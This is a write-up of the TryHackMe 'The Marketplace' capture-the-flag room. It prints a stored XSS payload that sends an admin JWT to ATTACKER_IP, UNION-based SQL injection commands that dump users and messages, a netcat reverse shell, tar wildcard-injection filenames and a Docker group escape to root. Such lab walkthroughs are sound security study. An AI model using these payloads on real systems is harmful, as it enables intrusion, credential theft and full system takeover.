# TryHackMe - The Marketplace

* **Platform:** TryHackMe
* **Room:** The Marketplace
* **Difficulty:** Medium
* **Tools Used:** Nmap, Gobuster, Burp Suite, netcat, SSH, Docker


## TL;DR Summary

```txt
       Port Enumeration
              ↓
       Web Enumeration
              ↓
          Stored XSS
              ↓
       Admin JWT Token
              ↓
        Admin Panel
              ↓
        SQL Injection
              ↓
       Database Enumeration
              ↓
          Jake SSH Access
              ↓
       Tar Wildcard Injection
              ↓
        Michael User Access
              ↓
          Docker Group
              ↓
             Root
```

## Enumeration

Set the target IP:

```bash
export ip=10.10.10.10
```

Run an Nmap scan to identify open ports and running services:

```bash
nmap -sC -sV -p- $ip
22/tcp      open  ssh
80/tcp      open  http
32768/tcp   open  http
```

The scan revealed three open ports:

- SSH on port `22`
- Nginx web server on port `80`
- Node.js web server on port `32768`

Next, enumerate the web server:

```bash
gobuster dir -u http://$ip -w /usr/share/wordlists/dirb/common.txt
/admin
```

Check the `robots.txt` file:

```bash
curl http://$ip/robots.txt
/admin
```

The `/admin` endpoint is disallowed in `robots.txt`, making it an interesting page to investigate.

I created an account on the website and found that users could create product listings. The listing description accepted HTML input, which indicated a possible stored XSS vulnerability.

## Analysis

The application stores user-created listings and allows them to be reported to an administrator.

The administrator reviews reported listings using a privileged session. If JavaScript is stored inside a listing, it can execute in the administrator's browser.

The application uses a JWT token stored in the browser to identify the current user and role.

## Exploitation

Create a new listing and place the following stored XSS payload in the description:

```bash
<script>location='http://ATTACKER_IP/?token='+encodeURIComponent(localStorage.getItem('token'));</script>
```

Start a listener to capture the administrator's request:

```bash
nc -lvnp 8000
listening on [any] 8000 ...
```

Report the malicious listing to the administrator.

The administrator opens the listing, and the JavaScript redirects the browser to the attacker machine with the administrator's JWT:

```bash
GET /?token=******************************** HTTP/1.1
```

The captured value is the administrator's JWT token.

Replace the token in the browser's local storage:

```bash
localStorage.setItem("token", "********************************")
```

Refresh the website and open the administration panel:

```bash
curl -s "http://$ip/admin"
```

The administration panel is now accessible. The first flag is present in the panel:

```bash
Flag 1: ********************************
```

The administration panel contains a user parameter:

```bash
curl -s "http://$ip/admin?user=1"
```

Test the parameter for SQL injection:

```bash
curl -G "http://$ip/admin" --data-urlencode "user=0 UNION SELECT 1,2,3,4-- -"
```

The response confirms that the query contains four columns.

Enumerate the available databases:

```bash
curl -G "http://$ip/admin" --data-urlencode "user=0 UNION SELECT 1,group_concat(schema_name),3,4 FROM information_schema.schemata-- -"
information_schema,marketplace,mysql,performance_schema,sys
```

Enumerate the tables in the `marketplace` database:

```bash
curl -G "http://$ip/admin" --data-urlencode "user=0 UNION SELECT 1,group_concat(table_name),3,4 FROM information_schema.tables WHERE table_schema='marketplace'-- -"
items,messages,users
```

Enumerate the columns in the `users` table:

```bash
curl -G "http://$ip/admin" --data-urlencode "user=0 UNION SELECT group_concat(column_name),2,3,4 FROM information_schema.columns WHERE table_name='users'-- -"
id,username,password,isAdministrator
```

Dump the user records:

```bash
curl -G "http://$ip/admin" --data-urlencode "user=0 UNION SELECT 1,group_concat(id,':',username,':',password,':',isAdministrator,'\\n'),3,4 FROM marketplace.users-- -"
1:system:********************************:1
2:jake:********************************:0
3:michael:********************************:0
```

The output contains usernames and password hashes, but the hashes do not provide a direct login.

Enumerate the columns in the `messages` table:

```bash
curl -G "http://$ip/admin" --data-urlencode "user=0 UNION SELECT group_concat(column_name,'\\n'),2,3,4 FROM information_schema.columns WHERE table_name='messages'-- -"
id,is_read,message_content,user_from,user_to
```

Dump the message contents:

```bash
curl -G "http://$ip/admin" --data-urlencode "user=0 UNION SELECT 1,group_concat(message_content,'\\n'),3,4 FROM marketplace.messages-- -"
Your new password is: ********************************
```

The message contains a temporary SSH password related to the `jake` user.

Connect through SSH:

```bash
ssh jake@$ip
jake@the-marketplace's password: ********************************
jake@the-marketplace:~$
```

Read the user flag:

```bash
cat user.txt
********************************
```

## Privilege Escalation

Check the available sudo permissions:

```bash
sudo -l
User jake may run the following commands on the-marketplace:
    (michael) NOPASSWD: /opt/backups/backup.sh
```

The `backup.sh` script is owned by `michael`:

```bash
cat /opt/backups/backup.sh
#!/bin/bash
echo "Backing up files...";
tar cf /opt/backups/backup.tar *
```

The script uses a wildcard with `tar`. I used the wildcard to create malicious filenames that are interpreted as `tar` options.

Move to the backup directory:

```bash
cd /opt/backups
```

Create a reverse shell script:

```bash
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444>/tmp/f' > shell.sh
```

Create the malicious `tar` option files:

```bash
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > "--checkpoint=1"
```

Start a listener on the attacker machine:

```bash
nc -lvnp 4444
listening on [any] 4444 ...
```

Run the backup script as `michael`:

```bash
sudo -u michael /opt/backups/backup.sh
Backing up files...
Connection received from 10.10.10.10
```

Check the current user:

```bash
whoami
michael
```

Check the user's group memberships:

```bash
id
uid=1002(michael) gid=1002(michael) groups=1002(michael),999(docker)
```

The `michael` user belongs to the `docker` group.

Use Docker to mount the host filesystem and start a shell:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh
/ # whoami
root
```

Read the root flag:

```bash
cat /root/root.txt
********************************
```

## What We Learned

* **Stored XSS:** User-controlled listing content can execute JavaScript in an administrator's browser.
* **JWT Theft:** A stolen administrator token can provide access to restricted functionality.
* **SQL Injection:** A vulnerable parameter can be used to enumerate databases, tables, users, and messages.
* **Wildcard Injection:** Unsafe use of `tar *` can allow command execution through malicious filenames.
* **Docker Privileges:** Membership in the `docker` group can be abused to access the host filesystem as root.
